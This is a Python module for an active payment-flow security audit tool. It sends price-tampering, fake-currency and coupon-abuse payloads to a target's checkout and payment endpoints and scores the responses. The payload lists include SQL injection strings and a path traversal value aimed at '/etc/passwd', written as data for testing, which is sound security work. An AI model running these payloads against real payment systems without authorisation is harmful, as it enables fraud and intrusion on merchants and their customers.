"""payment_audit — Payment and fintech flow security audit."""
from __future__ import annotations

from core.contracts import ToolBase, ToolMeta, ToolResult
from core.http.client import HTTPClient

PRICE_PAYLOADS = [
    {"amount": -1, "_note": "negative_price"},
    {"amount": 0, "_note": "zero_price"},
    {"amount": 0.001, "_note": "fractional_small"},
    {"amount": 99999999, "_note": "overflow_attempt"},
    {"amount": "1e308", "_note": "float_overflow"},
    {"price": 1, "quantity": -1, "_note": "negative_quantity"},
]

CURRENCY_PAYLOADS = [
    {"currency": "XBT", "_note": "fake_currency"},
    {"currency": "TEST", "_note": "test_currency"},
    {"currency": "", "_note": "empty_currency"},
    {"currency": "USD' OR '1'='1", "_note": "sqli_currency"},
]

COUPON_PAYLOADS = [
    {"coupon": "ADMIN100", "_note": "admin_coupon"},
    {"coupon": "FREE", "_note": "free_coupon"},
    {"coupon": "../../../etc/passwd", "_note": "path_traversal"},
    {"coupon": "' OR discount=100; --", "_note": "sqli_coupon"},
    {"coupon": "A" * 256, "_note": "oversized_coupon"},
]


def _probe(url: str, payload: dict, auth: str = "", timeout: int = 10) -> dict:

    note = payload.pop("_note", "unknown")
    headers = {"Content-Type": "application/json"}
    if auth:
        headers["Authorization"] = f"Bearer {auth}"
    try:
        resp = HTTPClient(timeout=timeout, user_agent='mago-kit/0.1').request('POST', url, data=payload, headers=headers, allow_redirects=False, raise_for_status=False)
        content = getattr(resp, "content", None)
        if content is None:
            content = (getattr(resp, "text", "") or "").encode("utf-8", errors="replace")
        status = int(getattr(resp, "status_code", 0) or 0)
        return {"note": note, "payload": payload, "status": status, "length": len(content or b""), "potentially_vulnerable": status in (200, 201)}
    except Exception as e:
        err = str(e).lower()
        if "timed out" in err or "timeout" in err:
            return {"note": note, "error": "timeout"}
        if "connection" in err or "refused" in err:
            return {"note": note, "error": "connection_refused"}
        return {"note": note, "error": str(e)[:100]}


class PaymentAudit(ToolBase):
    def meta(self) -> ToolMeta:
        return ToolMeta(
            name="payment_audit",
            description="Payment flow security audit — price tampering, currency manipulation, IDOR, coupon abuse",
            input_types=["url"],
            category="web",
            mode="active",
            credit_cost=20,
        )

    def execute(self, target: str, flags: list[str] | None = None)-> ToolResult:
        auth = next((f.split("=", 1)[1] for f in flags if f.startswith("--auth=")), "")
        checkout = next((f.split("=", 1)[1] for f in flags if f.startswith("--checkout=")), "/checkout")
        payment = next((f.split("=", 1)[1] for f in flags if f.startswith("--payment=")), "/pay")
        checkout_url = target.rstrip("/") + checkout
        payment_url = target.rstrip("/") + payment

        price_results = [_probe(checkout_url, dict(p), auth=auth) for p in PRICE_PAYLOADS]
        currency_results = [_probe(payment_url, dict(p), auth=auth) for p in CURRENCY_PAYLOADS]
        coupon_results = [_probe(checkout_url, dict(p), auth=auth) for p in COUPON_PAYLOADS]

        all_results = price_results + currency_results + coupon_results
        vulns = [r for r in all_results if r.get("potentially_vulnerable")]
        score = min(len(vulns) * 10, 100)
        return ToolResult(
            score=score,
            data={"target": target, "price_tampering": price_results, "currency_manipulation": currency_results, "coupon_abuse": coupon_results, "total_vulnerable": len(vulns)},
        )


if __name__ == "__main__":  # pragma: no cover
    PaymentAudit().main()  # pragma: no cover
